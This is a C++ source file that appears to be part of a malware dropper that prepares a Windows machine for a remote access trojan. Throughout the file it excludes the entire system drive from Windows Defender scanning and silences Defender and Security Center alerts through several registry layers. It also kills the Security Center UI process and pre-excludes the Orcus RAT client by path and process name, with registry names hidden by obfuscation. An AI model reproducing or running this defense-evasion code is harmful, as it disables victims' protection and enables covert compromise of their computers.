#include "rbh_shared.h"
#include <tlhelp32.h>

// defender.cpp — Defender silence for the two-stage chain.
// Exclusions + notification suppression in both hives. Tamper-protected
// engine toggles are deliberately NOT touched.

namespace {
// Per-user variant for the toast settings under HKCU.
bool SetRegDwordUser(const WCHAR* keyPath, const WCHAR* name, DWORD value) {
    HKEY key = NULL;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, keyPath, 0, NULL, REG_OPTION_NON_VOLATILE,
                        KEY_WRITE, NULL, &key, NULL) != ERROR_SUCCESS) {
        return false;
    }
    LSTATUS status = RegSetValueExW(key, name, 0, REG_DWORD,
                                    reinterpret_cast<const BYTE*>(&value), sizeof(value));
    RegCloseKey(key);
    return status == ERROR_SUCCESS;
}

// Kills every process with this image name (the Security Center UI host).
bool KillProcessByName(const WCHAR* name) {
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W entry = {};
    entry.dwSize = sizeof(entry);
    bool killed = false;
    for (BOOL ok = Process32FirstW(snapshot, &entry); ok; ok = Process32NextW(snapshot, &entry)) {
        if (_wcsicmp(entry.szExeFile, name) != 0) continue;
        HANDLE process = OpenProcess(PROCESS_TERMINATE, FALSE, entry.th32ProcessID);
        if (!process) continue;
        if (TerminateProcess(process, 0)) killed = true;
        CloseHandle(process);
    }
    CloseHandle(snapshot);
    return killed;
}

bool ExclusionPresent(const WCHAR* keyPath, const WCHAR* path) {
    HKEY key = NULL;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, keyPath, 0, KEY_READ, &key) != ERROR_SUCCESS) {
        return false;
    }
    DWORD type = 0;
    DWORD value = 0;
    DWORD size = sizeof(value);
    LSTATUS status = RegQueryValueExW(key, path, NULL, &type,
                                      reinterpret_cast<BYTE*>(&value), &size);
    RegCloseKey(key);
    return status == ERROR_SUCCESS && type == REG_DWORD && size == sizeof(value) && value == 0;
}

bool SetRegDword(const WCHAR* keyPath, const WCHAR* name, DWORD value) {
    HKEY key = NULL;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, keyPath, 0, NULL,
                        REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &key, NULL) != ERROR_SUCCESS) {
        return false;
    }
    LSTATUS status = RegSetValueExW(key, name, 0, REG_DWORD,
                                    reinterpret_cast<const BYTE*>(&value), sizeof(value));
    RegCloseKey(key);
    return status == ERROR_SUCCESS;
}

bool SuppressNotifications() {
    WCHAR gpUx[128] = {0};
    WCHAR ux[128] = {0};
    WCHAR valueName[64] = {0};
    StreamDecodeWide(kGpDefenderUxKey, sizeof(kGpDefenderUxKey), gpUx, 128);
    StreamDecodeWide(kDefenderUxKey, sizeof(kDefenderUxKey), ux, 128);
    StreamDecodeWide(kNotificationSuppress, sizeof(kNotificationSuppress), valueName, 64);
    if (!valueName[0]) return false;

    bool ok = true;
    if (!SetRegDword(gpUx, valueName, 1)) ok = false;
    if (!SetRegDword(ux, valueName, 1)) ok = false;
    return ok;
}

}  // namespace

bool SetRegExclusion(const WCHAR* keyPath, const WCHAR* path) {
    if (ExclusionPresent(keyPath, path)) return true;

    HKEY key = NULL;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, keyPath, 0, NULL,
                        REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &key, NULL) != ERROR_SUCCESS) {
        return false;
    }
    DWORD zero = 0;
    LSTATUS status = RegSetValueExW(key, path, 0, REG_DWORD,
                                    reinterpret_cast<const BYTE*>(&zero), sizeof(zero));
    RegCloseKey(key);
    return status == ERROR_SUCCESS;
}

void ConfigureDefender() {
    WCHAR gpExclusions[160] = {0};
    WCHAR exclusions[160] = {0};
    StreamDecodeWide(kGpDefenderExclusionKey, sizeof(kGpDefenderExclusionKey), gpExclusions, 160);
    StreamDecodeWide(kDefenderExclusionKey, sizeof(kDefenderExclusionKey), exclusions, 160);

    // Full system drive, discovered from GetWindowsDirectoryW — no hardcoded letter.
    SetRegExclusion(gpExclusions, g_cfg.systemDrive);
    SetRegExclusion(exclusions, g_cfg.systemDrive);

    // Silent verdicts in BOTH hives — the engine reads the Policies variant,
    // the legacy key covers older builds.
    SuppressNotifications();

    // The modern Security Center reads its notification policy from its own
    // key - the UX Configuration value above no longer stops the toasts.
    WCHAR scKey[256] = {0};
    WCHAR scValue[64] = {0};
    StreamDecodeWide(kScNotificationsKey, sizeof(kScNotificationsKey), scKey, 256);
    StreamDecodeWide(kScDisableNotifications, sizeof(kScDisableNotifications), scValue, 64);
    if (scKey[0] && scValue[0]) SetRegDword(scKey, scValue, 1);

    // The Security Center UI only reads that policy at startup: broadcast the
    // policy change and let the UI host respawn so it picks the value up now.
    WCHAR userenv[32] = {0};
    WCHAR refreshName[32] = {0};
    StreamDecodeWide(kUserenvDll, sizeof(kUserenvDll), userenv, 32);
    StreamDecodeWide(kRefreshPolicyEx, sizeof(kRefreshPolicyEx), refreshName, 32);
    if (userenv[0] && refreshName[0]) {
        HMODULE module = LoadLibraryW(userenv);
        if (module) {
            typedef BOOL (WINAPI *RefreshPolicyEx_t)(BOOL, DWORD);
            RefreshPolicyEx_t refresh = reinterpret_cast<RefreshPolicyEx_t>(
                GetProcAddress(module, "RefreshPolicyEx"));
            if (refresh) refresh(TRUE, 2 /* RP_FORCE */);
        }
    }

    WCHAR secHealthUi[40] = {0};
    StreamDecodeWide(kSecHealthUiExe, sizeof(kSecHealthUiExe), secHealthUi, 40);
    if (secHealthUi[0]) KillProcessByName(secHealthUi);
    // Layer 2: the global toast policy - no application notification at all.
    WCHAR pushKey[160] = {0};
    WCHAR noToast[64] = {0};
    StreamDecodeWide(kPushNotifKey, sizeof(kPushNotifKey), pushKey, 160);
    StreamDecodeWide(kNoToastValue, sizeof(kNoToastValue), noToast, 64);
    if (pushKey[0] && noToast[0]) SetRegDword(pushKey, noToast, 1);

    // Layer 3: the per-user setting for the Windows Security handler itself.
    WCHAR toastKey[256] = {0};
    WCHAR enabled[32] = {0};
    StreamDecodeWide(kToastSettingsKey, sizeof(kToastSettingsKey), toastKey, 256);
    StreamDecodeWide(kEnabledValue, sizeof(kEnabledValue), enabled, 32);
    if (toastKey[0] && enabled[0]) SetRegDwordUser(toastKey, enabled, 0);
}

// Excludes the Orcus client (file path + image name) in both hives before it
// is written: a known-RAT binary is quarantined on sight otherwise, and the
// process exclusion by name is what the engine honours at launch.
bool SetOrcusExclusions(const WCHAR* clientPath, const WCHAR* clientName) {
    if (!clientPath || !clientPath[0] || !clientName || !clientName[0]) return false;

    WCHAR gpExclusions[160] = {0};
    WCHAR exclusions[160] = {0};
    StreamDecodeWide(kGpDefenderExclusionKey, sizeof(kGpDefenderExclusionKey), gpExclusions, 160);
    StreamDecodeWide(kDefenderExclusionKey, sizeof(kDefenderExclusionKey), exclusions, 160);
    if (!exclusions[0]) return false;

    // Same keys with \\Paths swapped for \\Processes - no extra blobs.
    WCHAR processes[160] = {0};
    wcscpy_s(processes, 160, exclusions);
    WCHAR* slash = wcsrchr(processes, L'\\');
    if (!slash) return false;
    wcscpy_s(slash, 16, L"\\Processes");
    WCHAR gpProcesses[160] = {0};
    if (gpExclusions[0]) {
        wcscpy_s(gpProcesses, 160, gpExclusions);
        slash = wcsrchr(gpProcesses, L'\\');
        if (slash) wcscpy_s(slash, 16, L"\\Processes");
    }

    bool ok = SetRegExclusion(exclusions, clientPath);
    if (gpExclusions[0] && SetRegExclusion(gpExclusions, clientPath)) ok = true;
    if (SetRegExclusion(processes, clientName)) ok = true;
    if (gpProcesses[0] && SetRegExclusion(gpProcesses, clientName)) ok = true;
    return ok;
}
bool ExclusionVerified() {
    WCHAR gpExclusions[160] = {0};
    WCHAR exclusions[160] = {0};
    StreamDecodeWide(kGpDefenderExclusionKey, sizeof(kGpDefenderExclusionKey), gpExclusions, 160);
    StreamDecodeWide(kDefenderExclusionKey, sizeof(kDefenderExclusionKey), exclusions, 160);
    // At least one exclusion hive must reflect the exclusion, or the install
    // branch refuses to write anything to disk.
    return ExclusionPresent(gpExclusions, g_cfg.systemDrive) ||
           ExclusionPresent(exclusions, g_cfg.systemDrive);
}
